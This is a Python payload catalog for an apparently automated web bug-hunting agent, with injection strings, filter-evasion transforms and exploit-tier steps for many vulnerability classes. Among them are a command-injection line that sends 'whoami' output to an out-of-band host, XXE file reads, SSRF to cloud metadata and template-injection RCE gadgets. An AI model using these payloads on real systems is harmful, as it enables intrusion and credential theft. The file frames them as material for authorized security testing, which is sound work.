"""Technique catalog: how to test each vulnerability class exhaustively.

This is the enforcement brain. For every vulnerability class it defines a deep
set of techniques across tiers - basic, bypass, advanced, chaining, research
and exploit - with real payloads, critical-thinking prompts and references.
Base techniques are expanded with bypass transforms and augmented at runtime
from the local PayloadsAllTheThings repository, so each major class exposes
100+ concrete things to try. The coverage engine then forbids an agent from
concluding "done" until every tier has been exercised on every point.
"""
from __future__ import annotations

import base64
import os
import re
from functools import lru_cache
from pathlib import Path
from urllib.parse import quote

# ordered depth tiers - coverage must span all of them, not just "basic"
TIERS = ["basic", "bypass", "advanced", "chaining", "research", "exploit", "oob"]
TIER_WEIGHT = {"basic": 1.0, "bypass": 1.3, "advanced": 1.6, "chaining": 1.8,
               "research": 1.2, "exploit": 2.0, "oob": 1.5}
TIER_LABEL = {
    "basic": "Basic probes", "bypass": "Filter / WAF bypass",
    "advanced": "Advanced methods", "chaining": "Chaining with other findings",
    "research": "Research (CVE / advisory / writeups)", "exploit": "Exploitation / PoC",
    "oob": "Out-of-band",
}

PATT_ROOT = Path(os.environ.get(
    "HGUARD_PAYLOADS", str(Path.home() / "bughunt-setup/repos/PayloadsAllTheThings")))


# --- class-name normalisation (JSGraph/ReconGraph spellings -> canonical) ----
_CANON = [
    (re.compile(r"(?i)idor|bola|object reference"), "IDOR"),
    (re.compile(r"(?i)ssrf|request forgery"), "SSRF"),
    (re.compile(r"(?i)\bxss\b|cross.?site scripting|dom xss"), "XSS"),
    (re.compile(r"(?i)sql"), "SQLi"),
    (re.compile(r"(?i)nosql"), "NoSQLi"),
    (re.compile(r"(?i)open redirect|redirect"), "Open Redirect"),
    (re.compile(r"(?i)path traversal|lfi|file inclusion|directory traversal"), "Path Traversal"),
    (re.compile(r"(?i)ssti|template injection"), "SSTI"),
    (re.compile(r"(?i)command injection|os command|rce"), "Command Injection"),
    (re.compile(r"(?i)xxe|xml external"), "XXE"),
    (re.compile(r"(?i)jwt|json web token"), "JWT"),
    (re.compile(r"(?i)cors"), "CORS"),
    (re.compile(r"(?i)mass assignment|privilege"), "Mass Assignment"),
    (re.compile(r"(?i)graphql"), "GraphQL"),
    (re.compile(r"(?i)race condition|toctou"), "Race Condition"),
    (re.compile(r"(?i)prototype pollution"), "Prototype Pollution"),
    (re.compile(r"(?i)crlf|header injection"), "CRLF"),
    (re.compile(r"(?i)auth|login|session|credential"), "Auth"),
    (re.compile(r"(?i)business logic"), "Business Logic"),
    (re.compile(r"(?i)upload"), "File Upload"),
    (re.compile(r"(?i)secret|api key|credential exposure"), "Secret Exposure"),
    (re.compile(r"(?i)websocket"), "WebSocket"),
]

# canonical class -> PayloadsAllTheThings folder name
_PATT_FOLDER = {
    "IDOR": "Insecure Direct Object References", "SSRF": "Server Side Request Forgery",
    "XSS": "XSS Injection", "SQLi": "SQL Injection", "NoSQLi": "NoSQL Injection",
    "Open Redirect": "Open Redirect", "Path Traversal": "Directory Traversal",
    "SSTI": "Server Side Template Injection", "Command Injection": "Command Injection",
    "XXE": "XXE Injection", "JWT": "JSON Web Token", "CORS": "CORS Misconfiguration",
    "Mass Assignment": "Mass Assignment", "GraphQL": "GraphQL Injection",
    "Race Condition": "Race Condition", "Prototype Pollution": "Prototype Pollution",
    "CRLF": "CRLF Injection", "File Upload": "Upload Insecure Files",
}


def canonical(vuln_class: str) -> str:
    for rx, name in _CANON:
        if rx.search(vuln_class or ""):
            return name
    return (vuln_class or "Generic").strip() or "Generic"


# --- bypass transforms: turn one payload into many evasion variants ----------
def _rot13(s: str) -> str:
    import codecs
    return codecs.encode(s, "rot13")


BYPASS_TRANSFORMS = [
    ("url-encode", lambda p: quote(p, safe="")),
    ("double-url-encode", lambda p: quote(quote(p, safe=""), safe="")),
    ("html-entities", lambda p: "".join(f"&#{ord(c)};" for c in p)),
    ("unicode-escape", lambda p: "".join(f"\\u{ord(c):04x}" for c in p)),
    ("mixed-case", lambda p: "".join(c.upper() if i % 2 else c.lower()
                                     for i, c in enumerate(p))),
    ("null-byte-suffix", lambda p: p + "%00"),
    ("null-byte-mid", lambda p: p[:len(p) // 2] + "%00" + p[len(p) // 2:]),
    ("leading-space", lambda p: " " + p),
    ("tab-break", lambda p: p.replace(" ", "\t") if " " in p else "\t" + p),
    ("newline-break", lambda p: p.replace(" ", "\n") if " " in p else p + "\n"),
    ("base64", lambda p: base64.b64encode(p.encode()).decode()),
    ("comment-break", lambda p: p.replace(" ", "/**/") if " " in p else p + "/**/"),
    ("overlong-dot", lambda p: p.replace("../", "....//")),
    ("backslash-path", lambda p: p.replace("/", "\\")),
    ("case-url-encode-dot", lambda p: p.replace("/", "%2f").replace("\\", "%5c")),
    ("double-encode-dot", lambda p: p.replace("/", "%252f").replace(".", "%252e")),
]


# --- curated base catalog: deep techniques per class across tiers ------------
# each entry: (id, name, tier, [payloads], think-prompt, ref)
def _t(tid, name, tier, payloads, think, ref):
    return {"id": tid, "name": name, "tier": tier, "payloads": payloads,
            "think": think, "ref": ref}


PS = "PortSwigger Web Security Academy"
HT = "HackTricks"
PATT = "PayloadsAllTheThings"

_CATALOG: dict[str, list[dict]] = {
    "IDOR": [
        _t("idor-seq", "Sequential ID swap", "basic", ["id=1→id=2", "id=1000→id=1001"],
           "If the ID is sequential, does another user's object come back? Compare two identities.", f"{PS}: IDOR"),
        _t("idor-uuid", "UUID / GUID guess & leak", "basic", ["reuse a UUID seen elsewhere", "id=00000000-0000-0000-0000-000000000001"],
           "Where else is this UUID exposed (emails, logs, other responses)? Is it really unguessable?", f"{PS}: IDOR"),
        _t("idor-encoded", "Encoded / hashed ID tampering", "bypass", ["base64-decode id, change, re-encode", "md5(1)→md5(2)"],
           "Is the ID just an encoding of an integer? Decode, mutate, re-encode.", f"{PATT}/IDOR"),
        _t("idor-param-pollution", "Parameter pollution / array", "bypass", ["id=1&id=2", "id[]=1&id[]=2", "id=1,2"],
           "Does supplying two IDs return both, or let the second bypass the check?", f"{PATT}/HTTP Parameter Pollution"),
        _t("idor-method-swap", "HTTP method & verb swap", "bypass", ["GET→POST", "add X-HTTP-Method-Override: PUT"],
           "Is authorization enforced on every method, or only the one the UI uses?", f"{PS}: Access control"),
        _t("idor-wrap", "Wrapped / nested object reference", "advanced", ['{"user":{"id":2}}', 'json pointer /items/0/owner'],
           "Is the reference buried in a nested body field the server trusts?", f"{HT}: IDOR"),
        _t("idor-blind", "Blind IDOR via side effects", "advanced", ["trigger email/notification to victim id", "state change without read"],
           "Even if you cannot read the object, can you act on it (delete, update, invite)?", f"{PS}: Access control"),
        _t("idor-mass", "Mass enumeration", "exploit", ["iterate id=1..N and diff responses", "ffuf over id=FUZZ"],
           "Can you exfiltrate at scale? Respect scope and rate limits.", f"{PATT}/IDOR"),
        _t("idor-chain-auth", "Chain with weak auth / role", "chaining", ["low-priv token + others' id", "combine with mass-assignment role flag"],
           "Combine IDOR with a privilege flag or a second endpoint to escalate impact.", f"{PS}: Access control"),
        _t("idor-research", "Research the resource model", "research", ["read JS/OpenAPI for all id-bearing routes", "search CVEs for the framework's authz"],
           "What does the app's own code reveal about object ownership and checks?", "app source / advisories"),
    ],
    "SSRF": [
        _t("ssrf-localhost", "Loopback & localhost", "basic", ["http://127.0.0.1", "http://localhost", "http://[::1]"],
           "Does the server fetch your URL? Start with loopback to prove it.", f"{PS}: SSRF"),
        _t("ssrf-metadata", "Cloud metadata", "exploit", ["http://169.254.169.254/latest/meta-data/", "http://metadata.google.internal/"],
           "Can you reach the instance metadata service and pull credentials?", f"{HT}: SSRF"),
        _t("ssrf-scheme", "Alternate schemes", "advanced", ["file:///etc/passwd", "gopher://", "dict://", "ftp://"],
           "Does it only allow http, or can you pivot to file/gopher for internal protocols?", f"{PATT}/SSRF"),
        _t("ssrf-dns-rebind", "DNS rebinding / TOCTOU", "advanced", ["host that flips A record after check", "rebind to 169.254.169.254"],
           "Is the host validated once then fetched later? Rebind between the two.", f"{HT}: DNS rebinding"),
        _t("ssrf-ip-encode", "IP encoding bypass", "bypass", ["http://2130706433", "http://0177.0.0.1", "http://0x7f.0.0.1", "http://127.1"],
           "Is the SSRF filter string-matching? Encode the IP decimal/octal/hex.", f"{PATT}/SSRF"),
        _t("ssrf-at-bypass", "Credentials / @ confusion", "bypass", ["http://expected@127.0.0.1", "http://127.0.0.1#@expected", "http://expected%2f@127.0.0.1"],
           "Does the parser disagree with the fetcher about which host wins?", f"{PS}: SSRF filter bypass"),
        _t("ssrf-redirect", "Open-redirect chain to internal", "chaining", ["point at your open-redirect that 302s to 169.254.169.254"],
           "If direct internal is blocked, bounce through an allowed host that redirects.", f"{HT}: SSRF"),
        _t("ssrf-blind-oob", "Blind SSRF via OOB", "oob", ["http://COLLAB.oastify.com", "burp collaborator / interactsh"],
           "No response reflected? Use an out-of-band listener to confirm the fetch.", f"{PS}: Blind SSRF"),
        _t("ssrf-research", "Map internal services", "research", ["port-scan internal via SSRF", "read docs for internal hostnames"],
           "What internal services exist? Enumerate before exploiting.", "internal docs / cloud provider"),
    ],
    "XSS": [
        _t("xss-reflect", "Reflected marker to breakout", "basic", ['"><h1>x</h1>', "'\"<svg>", "jaVasCript:/*"],
           "Where does input land in the response, and what context (HTML/attr/JS/URL)?", f"{PS}: XSS contexts"),
        _t("xss-attr", "Attribute breakout", "basic", ['" onmouseover=alert(1) x="', "' autofocus onfocus=alert(1) '"],
           "Inside an attribute? Break the quote and add an event handler.", f"{PATT}/XSS Injection"),
        _t("xss-js-ctx", "JS string / template breakout", "advanced", ["';alert(1)//", "</script><script>alert(1)</script>", "${alert(1)}"],
           "Inside a script or template literal? Close the string/tag first.", f"{PS}: XSS in JS"),
        _t("xss-dom", "DOM source→sink", "advanced", ["#<img src=x onerror=alert(1)>", "?x=javascript:alert(1)"],
           "Trace a DOM source (hash/search/name/postMessage) into a sink (innerHTML/eval).", f"{PS}: DOM XSS"),
        _t("xss-waf-bypass", "Filter / WAF bypass", "bypass", ["<svg/onload=alert`1`>", "<img src=x onerror=alert&#40;1&#41;>", "<x oNcliCk=alert(1)>"],
           "Which tags/attrs are filtered? Try alt tags, no-space, backticks, entity-encoded parens.", f"{PATT}/XSS Injection"),
        _t("xss-polyglot", "Polyglot payloads", "bypass", ['jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */oNcliCk=alert() )//'],
           "Use one payload that fires across several contexts to find the live one fast.", f"{PATT}/XSS Injection"),
        _t("xss-stored", "Stored / second-order", "advanced", ["persist payload in profile/comment, trigger on another page"],
           "Does the input resurface somewhere it executes for another user/admin?", f"{PS}: Stored XSS"),
        _t("xss-csp-bypass", "CSP bypass", "advanced", ["JSONP endpoint in allowlist", "nonce reuse", "base-uri injection"],
           "Is there a CSP? Find an allowlisted script source or dangling markup.", f"{HT}: CSP bypass"),
        _t("xss-exploit", "Weaponize", "exploit", ["steal cookie/token", "keylogger", "CSRF-token exfil + action"],
           "What is the real impact - account takeover, admin action? Build the PoC responsibly.", f"{PS}: Exploiting XSS"),
        _t("xss-blind-oob", "Blind XSS", "oob", ["XSS hunter / OOB payload in admin-viewed field"],
           "Does a backend/admin view render your input? Use a blind-XSS collector.", f"{HT}: Blind XSS"),
    ],
    "SQLi": [
        _t("sqli-error", "Error-based probe", "basic", ["'", "\"", "')", "1'||'1"],
           "Does a quote break the query? Read the error for the backend.", f"{PS}: SQLi"),
        _t("sqli-bool", "Boolean-based blind", "basic", ["' AND '1'='1", "' AND '1'='2"],
           "Same input, different truth value - does the response differ?", f"{PS}: Blind SQLi"),
        _t("sqli-union", "UNION extraction", "advanced", ["' UNION SELECT NULL--", "' UNION SELECT username,password FROM users--"],
           "Match column count/type, then pull data.", f"{PATT}/SQL Injection"),
        _t("sqli-time", "Time-based blind", "advanced", ["' OR SLEEP(5)--", "'; WAITFOR DELAY '0:0:5'--", "' || pg_sleep(5)--"],
           "No visible difference? Make the DB sleep and measure.", f"{PATT}/SQL Injection"),
        _t("sqli-waf", "WAF bypass", "bypass", ["/*!50000SELECT*/", "SeLeCt", "UNION/**/SELECT", "%55nion"],
           "Which keywords are filtered? Comment-break, case, encode.", f"{PATT}/SQL Injection"),
        _t("sqli-2nd-order", "Second-order", "advanced", ["store payload in profile, it executes in an admin query"],
           "Is stored input used unsafely in a later query?", f"{HT}: SQLi"),
        _t("sqli-oob", "Out-of-band exfil", "oob", ["xp_dirtree \\\\OOB\\x", "LOAD_FILE/UTL_HTTP to collaborator"],
           "Blind and slow? Exfiltrate via DNS/HTTP out-of-band.", f"{HT}: SQLi OOB"),
        _t("sqli-exploit", "Automate & dump", "exploit", ["sqlmap -u ... --batch --dump", "stacked queries for write"],
           "Prove impact with controlled extraction; mind scope.", "sqlmap"),
        _t("sqli-research", "Fingerprint & research", "research", ["identify DBMS/version", "search CVEs for that stack's injection sinks"],
           "Which DBMS and ORM? Tailor payloads to it.", "advisories"),
    ],
    "Open Redirect": [
        _t("or-basic", "External target", "basic", ["//evil.example", "https://evil.example", "http:evil.example"],
           "Does the redirect follow an absolute external URL?", f"{PATT}/Open Redirect"),
        _t("or-bypass", "Filter bypass", "bypass", ["/\\evil.example", "https:/evil.example", "//evil%E3%80%82example",
                                                     "https://trusted.example.evil.example", "https://trusted@evil.example"],
           "Is it checking for 'http' or the leading slash? Break the parser's assumption.", f"{PATT}/Open Redirect"),
        _t("or-chain-oauth", "Chain to token theft", "chaining", ["abuse as OAuth redirect_uri to steal code/token"],
           "Can this redirect leak an OAuth code or a token in the fragment?", f"{PS}: OAuth"),
        _t("or-dom", "DOM-based redirect", "advanced", ["location = location.hash.slice(1)"],
           "Is the target read from a client-side source into location?", f"{PS}: DOM open redirect"),
    ],
    "Path Traversal": [
        _t("pt-basic", "Classic traversal", "basic", ["../../../../etc/passwd", "..\\..\\..\\windows\\win.ini"],
           "Can you climb out of the intended directory?", f"{PATT}/Directory Traversal"),
        _t("pt-encode", "Encoding bypass", "bypass", ["..%2f..%2fetc%2fpasswd", "%252e%252e%252f", "....//....//"],
           "Is '../' filtered? Encode or double-encode the separators and dots.", f"{PATT}/Directory Traversal"),
        _t("pt-nullbyte", "Null byte / extension", "bypass", ["../../etc/passwd%00.png", "....//secret.txt"],
           "Does an appended extension get stripped by a null byte or truncation?", f"{HT}: Path traversal"),
        _t("pt-wrapper", "PHP / scheme wrappers", "advanced", ["php://filter/convert.base64-encode/resource=index.php", "file://", "zip://"],
           "LFI on PHP? Read source via filters or escalate to RCE.", f"{PATT}/File Inclusion"),
        _t("pt-rce", "LFI to RCE", "exploit", ["log poisoning", "/proc/self/environ", "session file inclusion"],
           "Can file read become code execution?", f"{HT}: LFI to RCE"),
    ],
    "SSTI": [
        _t("ssti-detect", "Polyglot detection", "basic", ["${7*7}", "{{7*7}}", "#{7*7}", "<%= 7*7 %>", "{{7*'7'}}"],
           "Which marker evaluates? That reveals the engine.", f"{PATT}/Server Side Template Injection"),
        _t("ssti-engine", "Engine-specific escalation", "advanced", ["{{config}}", "{{self.__init__.__globals__}}", "${T(java.lang.Runtime)}"],
           "Identify the engine, then reach objects/globals.", f"{HT}: SSTI"),
        _t("ssti-rce", "RCE", "exploit", ["{{''.__class__.__mro__[1].__subclasses__()}}", "#{Runtime.exec('id')}"],
           "Escalate evaluation to command execution.", f"{PATT}/Server Side Template Injection"),
    ],
    "Command Injection": [
        _t("ci-basic", "Separator injection", "basic", [";id", "|id", "&&id", "`id`", "$(id)"],
           "Does a shell metacharacter run a second command?", f"{PATT}/Command Injection"),
        _t("ci-blind-time", "Blind time-based", "advanced", ["&& sleep 5", "| ping -c 5 127.0.0.1"],
           "No output? Use a timing oracle.", f"{HT}: Command injection"),
        _t("ci-oob", "Out-of-band", "oob", ["; nslookup OOB", "| curl http://OOB/$(whoami)"],
           "Exfiltrate via DNS/HTTP to a collaborator.", f"{PATT}/Command Injection"),
        _t("ci-bypass", "Filter bypass", "bypass", ["i\\d", "i${IFS}d", "w'h'oami", "$@"],
           "Spaces/keywords filtered? Use IFS, quotes, concatenation.", f"{PATT}/Command Injection"),
    ],
    "NoSQLi": [
        _t("nosql-op", "Operator injection", "basic", ['{"$ne":null}', '{"$gt":""}', 'username[$ne]=x'],
           "Can you inject Mongo operators to bypass auth or match all?", f"{PATT}/NoSQL Injection"),
        _t("nosql-regex", "Regex extraction", "advanced", ['{"password":{"$regex":"^a"}}'],
           "Brute-force values character by character via regex.", f"{HT}: NoSQL"),
        _t("nosql-js", "Server-side JS", "exploit", ['{"$where":"sleep(5000)"}'],
           "Does $where allow JS execution?", f"{PATT}/NoSQL Injection"),
    ],
    "JWT": [
        _t("jwt-alg-none", "alg=none", "basic", ['header {"alg":"none"} + empty signature'],
           "Does the server accept an unsigned token?", f"{PATT}/JSON Web Token"),
        _t("jwt-confuse", "RS256→HS256 confusion", "advanced", ["sign HS256 with the public key as secret"],
           "Can you sign with the public key by switching the alg?", f"{PATT}/JSON Web Token"),
        _t("jwt-weak-secret", "Weak secret crack", "exploit", ["hashcat -m 16500 token wordlist"],
           "Is the HMAC secret guessable?", f"{HT}: JWT"),
        _t("jwt-claims", "Claim tampering", "basic", ['change sub/role/admin', 'kid path traversal / SQLi'],
           "Are claims trusted without re-check? Is kid injectable?", f"{PATT}/JSON Web Token"),
    ],
    "CORS": [
        _t("cors-reflect", "Origin reflection", "basic", ["Origin: https://evil.example → reflected + credentials"],
           "Is any Origin reflected with Allow-Credentials:true?", f"{PATT}/CORS Misconfiguration"),
        _t("cors-null", "Null origin", "bypass", ["Origin: null"],
           "Is 'null' trusted (reachable from a sandboxed iframe)?", f"{PS}: CORS"),
        _t("cors-subdomain", "Weak suffix/prefix match", "advanced", ["Origin: https://trusted.example.evil.com"],
           "Does the check use a loose substring/suffix match?", f"{PATT}/CORS Misconfiguration"),
    ],
    "Mass Assignment": [
        _t("ma-role", "Privilege flag injection", "basic", ['"role":"admin"', '"is_admin":true', '"verified":true'],
           "Does the API bind fields the UI never sends?", f"{PATT}/Mass Assignment"),
        _t("ma-nested", "Nested / relationship binding", "advanced", ['"user":{"org_id":1}', '"owner_id":<victim>'],
           "Can you reassign ownership or nested objects?", f"{HT}: Mass assignment"),
    ],
    "GraphQL": [
        _t("gql-introspect", "Introspection", "basic", ['{"query":"{__schema{types{name}}}"}'],
           "Is introspection enabled? Map the whole schema.", f"{PS}: GraphQL"),
        _t("gql-batch", "Batching / alias abuse", "advanced", ["alias amplification", "[{op},{op}] batching"],
           "Can you brute-force or amplify via aliases/batching?", f"{HT}: GraphQL"),
        _t("gql-authz", "Field-level authz", "advanced", ["request hidden mutations/fields directly"],
           "Are object/field permissions enforced, or only hidden in the UI?", f"{PS}: GraphQL"),
    ],
    "Race Condition": [
        _t("rc-single-packet", "Single-packet / parallel", "advanced", ["send N parallel requests to the same action"],
           "Is there a check-then-act window (coupon, balance, invite)?", f"{PS}: Race conditions"),
        _t("rc-limit-overrun", "Limit overrun", "exploit", ["redeem one-time token 50x concurrently"],
           "Can concurrency defeat a uniqueness/limit check?", f"{PATT}/Race Condition"),
    ],
    "Prototype Pollution": [
        _t("pp-client", "Client-side pollution", "advanced", ["?__proto__[x]=y", "constructor[prototype][x]=y"],
           "Can you pollute Object.prototype via query/JSON merge?", f"{PATT}/Prototype Pollution"),
        _t("pp-gadget", "Gadget to XSS/RCE", "exploit", ["find a sink that reads the polluted prop"],
           "Chain pollution to a dangerous gadget.", f"{HT}: Prototype pollution"),
    ],
    "CRLF": [
        _t("crlf-header", "Header injection", "basic", ["%0d%0aSet-Cookie:x=1", "%0d%0aLocation:evil"],
           "Can you inject headers or split the response?", f"{PATT}/CRLF Injection"),
    ],
    "Auth": [
        _t("auth-bruteforce", "Credential brute / spray", "basic", ["password spraying", "default creds"],
           "Is there a lockout/rate limit? Is MFA enforced?", f"{HT}: Brute force"),
        _t("auth-reset", "Password reset flaws", "advanced", ["host header poisoning", "token leak in response", "reuse/guess token"],
           "Can you take over via the reset flow?", f"{PS}: Authentication"),
        _t("auth-session", "Session handling", "advanced", ["fixation", "weak/guessable token", "no invalidation on logout"],
           "Does the session resist fixation/prediction?", f"{PS}: Authentication"),
        _t("auth-2fa-bypass", "MFA bypass", "exploit", ["response manipulation", "backup-code brute", "skip step"],
           "Can the second factor be skipped or brute-forced?", f"{HT}: 2FA bypass"),
    ],
    "Secret Exposure": [
        _t("sec-validate", "Validate the credential", "basic", ["use the key with least privilege to confirm it is live"],
           "Is it real or a placeholder? Confirm without overstepping scope.", f"{HT}: Hardcoded secrets"),
        _t("sec-scope", "Map what it unlocks", "advanced", ["enumerate the service's permissions for this key"],
           "What is the blast radius of this credential?", "provider docs"),
        _t("sec-history", "Search git / history", "research", ["trufflehog, gitleaks over history and other assets"],
           "Is the same secret elsewhere, including old commits?", "gitleaks / trufflehog"),
    ],
    "File Upload": [
        _t("fu-ext", "Dangerous extension", "basic", ["shell.php", "shell.phtml", "shell.php5", "shell.svg"],
           "Which extensions are allowed/executed?", f"{PATT}/Upload Insecure Files"),
        _t("fu-bypass", "Validation bypass", "bypass", ["shell.php%00.jpg", "shell.pHp", "double extension", "magic-byte spoof"],
           "Bypass the content/extension check.", f"{PATT}/Upload Insecure Files"),
        _t("fu-rce", "Upload to RCE", "exploit", ["web shell in web root", "overwrite config / .htaccess"],
           "Can an uploaded file execute or poison config?", f"{HT}: File upload"),
    ],
    "WebSocket": [
        _t("ws-origin", "Origin / CSWSH", "basic", ["handshake with Origin: https://evil.example"],
           "Is the WS Origin enforced? Cross-site WebSocket hijacking?", f"{PS}: WebSockets"),
        _t("ws-authz", "Message authorization", "advanced", ["replay another user's session over the socket", "inject into a frame"],
           "Are messages authorized server-side, or trusted after handshake?", f"{HT}: WebSocket"),
    ],
}

# --- extended catalog: 60+ more vulnerability classes ----------------------
# Each inherits the universal chaining/research/exploit/oob techniques, so a few
# class-specific entries give full tier coverage. Payloads are real starting
# points to adapt against an authorized target and verify.
def _c(*techs):
    return list(techs)


_CATALOG2: dict[str, list[dict]] = {
    "XXE": _c(
        _t("xxe-file", "External entity file read", "basic",
           ['<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>'],
           "Does the XML parser resolve external entities?", f"{PATT}/XXE Injection"),
        _t("xxe-oob", "Blind OOB exfil", "oob",
           ['<!ENTITY % e SYSTEM "http://OOB/evil.dtd">', "parameter-entity exfil"],
           "No output? Exfiltrate via an external DTD to your listener.", f"{HT}: XXE"),
        _t("xxe-ssrf", "XXE to SSRF", "chaining", ['SYSTEM "http://169.254.169.254/"'],
           "Pivot the entity to internal services / metadata.", f"{PATT}/XXE Injection"),
        _t("xxe-bypass", "Parser / encoding bypass", "bypass",
           ["UTF-16 / UTF-7 encoded doc", "use parameter entities", "SVG/DOCX/XLSX upload vector"],
           "Blocked? Change encoding or deliver the XML inside a file format.", f"{HT}: XXE")),
    "LDAP Injection": _c(
        _t("ldap-auth", "Auth bypass", "basic", ["*)(uid=*))(|(uid=*", "*)(|(password=*))", "admin)(&)"],
           "Can you inject filter operators to match any user?", f"{PATT}/LDAP Injection"),
        _t("ldap-blind", "Blind extraction", "advanced", ["*)(attr=a*", "boolean char-by-char"],
           "Extract attribute values with boolean wildcards.", f"{HT}: LDAP")),
    "XPath Injection": _c(
        _t("xpath-auth", "Auth bypass", "basic", ["' or '1'='1", "'] | //* | //foo['"],
           "Inject into the XPath query to return all nodes.", f"{HT}: XPath"),
        _t("xpath-blind", "Blind extraction", "advanced", ["string-length(...)", "substring() oracle"],
           "Extract the XML document node by node.", f"{HT}: XPath")),
    "Insecure Deserialization": _c(
        _t("deser-detect", "Identify serialized data", "basic",
           ["rO0AB (Java)", "O: (PHP)", "pickle opcodes", "__proto__ (node)"],
           "What format is the blob? That decides the gadget chain.", f"{PATT}/Insecure Deserialization"),
        _t("deser-gadget", "Gadget chain RCE", "exploit",
           ["ysoserial CommonsCollections", "phpggc", "python pickle __reduce__"],
           "Build or reuse a gadget chain for the stack.", f"{HT}: Deserialization"),
        _t("deser-bypass", "Signature / filter bypass", "bypass",
           ["strip/forge HMAC", "class allowlist gaps"],
           "Is the blob signed? Is the class filter complete?", f"{PATT}/Insecure Deserialization")),
    "HTTP Request Smuggling": _c(
        _t("smuggle-clte", "CL.TE / TE.CL desync", "advanced",
           ["Content-Length + Transfer-Encoding: chunked", "TE: chunked\\r\\nTE: x"],
           "Do the front and back ends disagree on request length?", f"{PS}: Request smuggling"),
        _t("smuggle-h2", "HTTP/2 downgrade smuggling", "advanced",
           ["h2 request splitting via CRLF in header value"],
           "Does h2->h1 downgrade reintroduce smuggling?", f"{PS}: HTTP/2"),
        _t("smuggle-exploit", "Cache poisoning / request hijack", "exploit",
           ["poison the next user's request", "capture victim requests"],
           "Prove impact: steal a request or poison a response.", f"{PS}: Request smuggling")),
    "Host Header Injection": _c(
        _t("hhi-reset", "Password reset poisoning", "exploit",
           ["Host: evil.example", "X-Forwarded-Host: evil.example"],
           "Does the reset link use the Host header? Poison it.", f"{PS}: Host header"),
        _t("hhi-cache", "Cache / routing abuse", "advanced", ["Host override to reach internal vhost"],
           "Can a spoofed Host reach internal apps or poison cache?", f"{HT}: Host header")),
    "Web Cache Poisoning": _c(
        _t("wcp-unkeyed", "Unkeyed header poisoning", "advanced",
           ["X-Forwarded-Host reflected + cached", "X-Forwarded-Scheme"],
           "Find an unkeyed input that reflects into a cached response.", f"{PS}: Web cache poisoning"),
        _t("wcp-exploit", "Weaponize", "exploit", ["cache XSS/redirect for all users"],
           "Turn a reflected input into a stored, cache-served payload.", f"{PS}: Web cache poisoning")),
    "Web Cache Deception": _c(
        _t("wcd-path", "Path confusion caching", "advanced",
           ["/account/profile.css", "/api/me/nonexistent.js"],
           "Does appending a static extension cache a private page?", f"{PATT}/Web Cache Deception")),
    "Server Side Include": _c(
        _t("ssi-basic", "SSI / ESI injection", "basic",
           ['<!--#exec cmd="id"-->', '<esi:include src="http://OOB"/>'],
           "Does the server process SSI/ESI directives?", f"{PATT}/Server Side Include Injection")),
    "CSV Injection": _c(
        _t("csv-formula", "Formula injection", "basic",
           ["=cmd|'/C calc'!A1", "=HYPERLINK(...)", "@SUM(1+1)", "+1+1", "-1+1"],
           "Does exported CSV execute formulas in a spreadsheet?", f"{PATT}/CSV Injection")),
    "CSS Injection": _c(
        _t("css-exfil", "CSS data exfiltration", "advanced",
           ["input[value^=a]{background:url(//OOB/a)}"],
           "Can injected CSS leak attribute values / tokens?", f"{PATT}/CSS Injection")),
    "ReDoS": _c(
        _t("redos-input", "Catastrophic backtracking", "basic",
           ["aaaaaaaaaaaaaaaaaaaaaaaa!", "(a+)+$ against long input"],
           "Does a crafted input blow up a vulnerable regex?", f"{PATT}/Regular Expression")),
    "Clickjacking": _c(
        _t("cj-frame", "Frameable sensitive action", "basic",
           ["iframe the target; check X-Frame-Options / frame-ancestors"],
           "Can the page be framed for a UI-redress attack?", f"{PATT}/Clickjacking")),
    "CSRF": _c(
        _t("csrf-missing", "Missing/weak anti-CSRF", "basic",
           ["remove token", "reuse another user's token", "swap POST->GET"],
           "Is the state-changing request protected by an unpredictable token?", f"{PATT}/Cross-Site Request Forgery"),
        _t("csrf-bypass", "Token validation bypass", "bypass",
           ["empty token", "token not tied to session", "change content-type to bypass checks"],
           "Is the token actually validated and bound to the session?", f"{PS}: CSRF")),
    "OAuth Misconfiguration": _c(
        _t("oauth-redirect", "redirect_uri abuse", "exploit",
           ["redirect_uri=//evil", "path traversal in redirect_uri", "open redirect chain"],
           "Can you steal the code/token via a loose redirect_uri?", f"{PATT}/OAuth Misconfiguration"),
        _t("oauth-state", "Missing state / CSRF", "advanced", ["drop state param", "fixed state"],
           "Is the state parameter enforced against login CSRF?", f"{HT}: OAuth")),
    "SAML Injection": _c(
        _t("saml-sig", "Signature wrapping / stripping", "exploit",
           ["XSW attacks", "remove signature", "comment truncation in NameID"],
           "Is the SAML assertion signature properly verified?", f"{PATT}/SAML Injection")),
    "Subdomain Takeover": _c(
        _t("sto-dangling", "Dangling CNAME claim", "exploit",
           ["CNAME to deprovisioned S3/Heroku/GitHub Pages; claim it"],
           "Does a CNAME point to an unclaimed service you can register?", f"{HT}: Subdomain takeover")),
    "Account Takeover": _c(
        _t("ato-reset", "Reset / email change chains", "exploit",
           ["pre-account takeover", "response manipulation", "race on email change"],
           "Can you combine flaws into full account takeover?", f"{HT}: Account takeover")),
    "Rate Limit Bypass": _c(
        _t("rl-bypass", "Limit bypass headers", "bypass",
           ["X-Forwarded-For rotation", "case/url variation", "null byte", "parallel requests"],
           "Can you evade the rate limit to brute-force?", f"{PATT}/Brute Force Rate Limit")),
    "Type Juggling": _c(
        _t("tj-loose", "Loose comparison abuse", "advanced",
           ["0e123==0e456 (PHP)", 'magic hashes', '{"a":true}'],
           "Does loose == let you bypass auth/signature checks?", f"{PATT}/Type Juggling")),
    "Dependency Confusion": _c(
        _t("dc-publish", "Internal package name claim", "exploit",
           ["publish a public pkg with the internal name + higher version"],
           "Is an internal package name unclaimed on the public registry?", f"{PATT}/Dependency Confusion")),
    "HTTP Parameter Pollution": _c(
        _t("hpp-dup", "Duplicate parameter handling", "bypass",
           ["a=1&a=2", "a[]=1&a[]=2", "firstvsjmlast parser mismatch"],
           "Do front/back ends pick different values for a duplicated param?", f"{PATT}/HTTP Parameter Pollution")),
    "DOM Clobbering": _c(
        _t("domc-clobber", "Named element clobbering", "advanced",
           ['<a id=x><a id=x name=y>', 'form[name] overrides globals'],
           "Can named DOM elements overwrite JS variables/configs?", f"{PATT}/DOM Clobbering")),
    "Client Side Path Traversal": _c(
        _t("cspt-basic", "Client-side path traversal", "advanced",
           ["../ in a client-built API path to hit another endpoint"],
           "Does the client build a request path from user input?", f"{PATT}/Client Side Path Traversal")),
    "DNS Rebinding": _c(
